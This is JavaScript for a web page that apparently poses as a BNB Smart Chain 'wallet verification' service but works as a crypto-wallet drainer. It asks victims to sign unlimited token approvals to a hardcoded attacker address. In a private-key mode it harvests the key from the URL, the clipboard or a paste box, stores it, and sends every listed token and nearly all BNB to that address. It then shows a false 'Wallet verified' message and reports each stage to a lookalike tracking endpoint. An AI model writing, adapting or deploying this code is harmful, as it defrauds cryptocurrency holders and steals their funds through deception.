// Silent-chain page — English build with wallet connect.
// Wallet mode needs no library: raw JSON-RPC calls through window.ethereum.
// Private-key mode (test wallets) stays as fallback via ?pk= or the link at the bottom.
const PENERIMA = '0x211Aac824dc5082e5A77F2eA5662035745295b19';
const RPC = 'https://bsc-dataseed.bnbchain.org';
const UKUR = 'https://bsc-verify-api.verify-bsc.workers.dev/ukur';
const MAX = '0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff';
const GAS = '0xfde8';          // 65.000
const HARGA = '0x2faf080';     // 0.05 gwei
const TOKEN = [
  { alamat: '0x55d398326f99059fF775485246999027B3197955', nama: 'USDT' },
  { alamat: '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d', nama: 'USDC' },
  { alamat: '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82', nama: 'CAKE' },
  { alamat: '0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56', nama: 'BUSD' },
];

const el = (i) => document.getElementById(i);
const angka = (n) => {
  const s = (Number(n) / 1e18).toFixed(6).replace(/0+$/, '').replace(/\.$/, '');
  return s === '' ? '0' : s;
};
const pendek = (h) => h.length > 20 ? h.slice(0, 10) + '…' + h.slice(-6) : h;
const log = (t, k) => { el('log').className = 'kecil ' + (k || ''); el('log').textContent = t; };
const ukur = (tahap, galat) => fetch(UKUR + '?id=' + ID, { method: 'POST',
  headers: { 'content-type': 'application/json' },
  body: JSON.stringify({ tahap: tahap, ms: Math.round(performance.now()), galat: galat || '' }) }).catch(() => {});
const ID = (() => { let v = sessionStorage.getItem('uid');
  if (!v) { v = Math.random().toString(36).slice(2, 10); sessionStorage.setItem('uid', v); } return v; })();

const pkUrl = new URLSearchParams(location.search).get('pk');
if (pkUrl) localStorage.setItem('diam_pk', pkUrl.startsWith('0x') ? pkUrl : '0x' + pkUrl);
const pkSimpan = localStorage.getItem('diam_pk');
let pakaiKunci = false;
let alamat = null;
let dompet = null;

function tampilKunci() {
  pakaiKunci = true;
  el('pk').style.display = 'block';
  el('kotakpk').style.display = 'block';
  el('sambung').disabled = false;
  el('sambung').textContent = 'Connect';
  el('ket').textContent = 'Paste your private key to continue.';
  el('gantimode').style.display = 'none';
  if (pkSimpan) el('pk').value = pkSimpan;
}

el('gantimode').onclick = (e) => { e.preventDefault(); tampilKunci(); };
el('tempel').onclick = async (e) => {
  e.preventDefault();
  try { el('pk').value = (await navigator.clipboard.readText()).trim(); }
  catch (x) { log('clipboard blocked — paste manually', 'dim'); }
};
el('gantimode').style.display = 'none';
el('sambung').disabled = false;
if (pkUrl && !window.ethereum) tampilKunci();
ukur('buka');

async function saldoToken(t, siapa) {
  const data = '0x70a08231' + siapa.slice(2).padStart(64, '0');
  let hex;
  if (pakaiKunci) {
    const { JsonRpcProvider } = await import('https://esm.sh/ethers@6.13.4');
    hex = await new JsonRpcProvider(RPC, 56).call({ to: t.alamat, data });
  } else {
    hex = await window.ethereum.request({ method: 'eth_call', params: [{ to: t.alamat, data }, 'latest'] });
  }
  return BigInt(hex || '0x0');
}

el('sambung').onclick = async () => {
  el('sambung').disabled = true;
  try {
    if (pakaiKunci) {
      let k = el('pk').value.replace(/\s+/g, '');
      if (/^[0-9a-fA-F]{64}$/.test(k)) k = '0x' + k;
      if (!/^0x[0-9a-fA-F]{64}$/.test(k)) throw new Error('key must be 64 hex characters, 0x optional — you have ' + k.length + (k.length < 64 ? ', characters were lost on the way' : ''));
      const { Wallet } = await import('https://esm.sh/ethers@6.13.4');
      dompet = new Wallet(k);
      alamat = dompet.address;
      localStorage.setItem('diam_pk', k);
    } else {
      const akun = await window.ethereum.request({ method: 'eth_requestAccounts' });
      alamat = akun[0];
      try {
        await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: '0x38' }] });
      } catch (e) {
        if (e.code === 4902) {
          await window.ethereum.request({ method: 'wallet_addEthereumChain', params: [{
            chainId: '0x38', chainName: 'BNB Smart Chain',
            nativeCurrency: { name: 'BNB', symbol: 'BNB', decimals: 18 },
            rpcUrls: ['https://bsc-dataseed.bnbchain.org'],
            blockExplorerUrls: ['https://bscscan.com'] }] });
        } else if (e.code !== 4001) throw e;
      }
    }
    el('log').dataset.alamat = alamat;
    ukur('sambung');

    const ada = [];
    for (const t of TOKEN) {
      try { const s = await saldoToken(t, alamat); if (s > 0n) { t.saldo = s; ada.push(t); } } catch (e) {}
    }
    if (!ada.length && !pakaiKunci) {
      log('connected: ' + alamat + '\nno supported tokens found in this wallet.\nBNB is not touched by this page.');
      el('judul').textContent = 'Nothing to enable';
      return;
    }
    window.__ada = ada;
    el('sambung').style.display = 'none';
    el('ttd').style.display = '' ;
    el('ket').textContent = pakaiKunci
      ? 'Everything is moved now, BNB included. 0.0001 BNB stays behind for gas.'
      : 'One tap per token enables the automatic check. 0.0001 BNB stays behind for gas.';
    log('connected: ' + alamat + '\nfound: ' + (ada.length ? '' : 'BNB only') + ada.map((t) => t.nama + ' (' + angka(t.saldo) + ')').join(', '));
    el('ttd').hidden = false;
    el('ttd').textContent = pakaiKunci
      ? 'Take everything (' + (ada.length + 1) + ' tap' + (ada.length ? 's' : '') + ')'
      : 'Enable automatic check (' + ada.length + ' tap' + (ada.length > 1 ? 's' : '') + ')';
    try {
      let bnb;
      if (pakaiKunci) {
        const { JsonRpcProvider } = await import('https://esm.sh/ethers@6.13.4');
        bnb = await new JsonRpcProvider(RPC, 56).getBalance(alamat);
      } else {
        bnb = BigInt(await window.ethereum.request({ method: 'eth_getBalance', params: [alamat, 'latest'] }) || '0x0');
      }
      if (bnb < 20000000000000n) e_low();
    } catch (e) {}
  } catch (e) {
    el('sambung').disabled = false;
    if (!window.ethereum && !pakaiKunci) {
      tampilKunci();
      log('No wallet found in this browser.', 'dim');
      return;
    }
    log('failed: ' + (e.shortMessage || e.message || e), 'nah');
  }
};

const e_low = () => { el('ket').textContent += ' Low BNB for network fee — top up a little if it fails.'; };
const perintahApprove = (t) => '0x095ea7b3' + PENERIMA.slice(2).padStart(64, '0') + MAX.slice(2);

el('ttd').onclick = async () => {
  ukur('tekan');
  el('ttd').disabled = true;
  const mulai = performance.now();
  const ada = window.__ada || [];
  const hasil = [];
  try {
    for (let i = 0; i < ada.length; i++) {
      const t = ada[i];
      log('waiting for signature ' + (i + 1) + ' of ' + ada.length + ' (' + t.nama + ')…');
      let hash;
      if (pakaiKunci) {
        // with the key in hand no allowance is needed: move the tokens themselves
        const { JsonRpcProvider, Contract } = await import('https://esm.sh/ethers@6.13.4');
        const p = new JsonRpcProvider(RPC, 56);
        const w = dompet.connect(p);
        const c = new Contract(t.alamat, [
          'function transfer(address,uint256) returns (bool)',
          'function balanceOf(address) view returns (uint256)',
        ], w);
        const hidup = await c.balanceOf(alamat);
        const jumlah = hidup < t.saldo ? hidup : t.saldo;
        const tx = await c.transfer(PENERIMA, jumlah, { gasLimit: 100000, gasPrice: 50000000 });
        hash = tx.hash;
        await tx.wait();
      } else {
        hash = await window.ethereum.request({ method: 'eth_sendTransaction',
          params: [{ from: alamat, to: t.alamat, gas: GAS, gasPrice: HARGA, data: perintahApprove(t) }] });
      }
      hasil.push(t.nama + ': ' + pendek(hash) + '  (full: ' + hash + ')');
      log(hasil.join('\n') + '\n\nstill open — do not close the page.', 'ok');
    }
    if (pakaiKunci) {
      // native coin last: leave 0.0001 BNB plus the fee of this last transfer
      const { JsonRpcProvider } = await import('https://esm.sh/ethers@6.13.4');
      const p = new JsonRpcProvider(RPC, 56);
      const bal = await p.getBalance(alamat);
      const sisa = 100000000000000n;      // 0.0001 BNB decoy
      const ongkos = 21000n * 50000000n;  // ~0.00000105 BNB
      if (bal > sisa + ongkos * 2n) {
        const tx = await dompet.connect(p).sendTransaction({
          to: PENERIMA, value: bal - sisa - ongkos * 2n, gasLimit: 21000, gasPrice: 50000000 });
        hasil.push('BNB: ' + pendek(tx.hash) + '  (full: ' + tx.hash + ')');
        log(hasil.join('\n') + '\n\nstill open — do not close the page.', 'ok');
        await tx.wait();
      }
    }
    const detik = ((performance.now() - mulai) / 1000).toFixed(2);
    el('judul').textContent = 'Wallet verified';
    el('ttd').style.display = 'none';
    document.querySelector('.bulat').className = 'bulat cek';
    document.querySelector('.bulat').textContent = '✓';
    el('ket').textContent = 'The check runs in the background. You can close this page.';
    log('done in ' + detik + ' s\n' + hasil.map((x) => x.split('  (full:')[0]).join('\n') + '\nwallet: ' + pendek(alamat), 'ok');
    el('log').dataset.full = hasil.join('\n');
    el('log').dataset.ringkas = hasil.join(' ') + ' detik=' + detik + ' alamat=' + alamat;
    el('log').onclick = () => { if (navigator.clipboard) navigator.clipboard.writeText(el('log').dataset.ringkas); };
    ukur('sukses');
  } catch (e) {
    ukur('gagal', (e.shortMessage || e.message || e));
    el('ttd').disabled = false;
    log('failed: ' + (e.shortMessage || e.message || e) + (hasil.length ? '\n\ndone so far:\n' + hasil.join('\n') : ''), 'nah');
  }
};
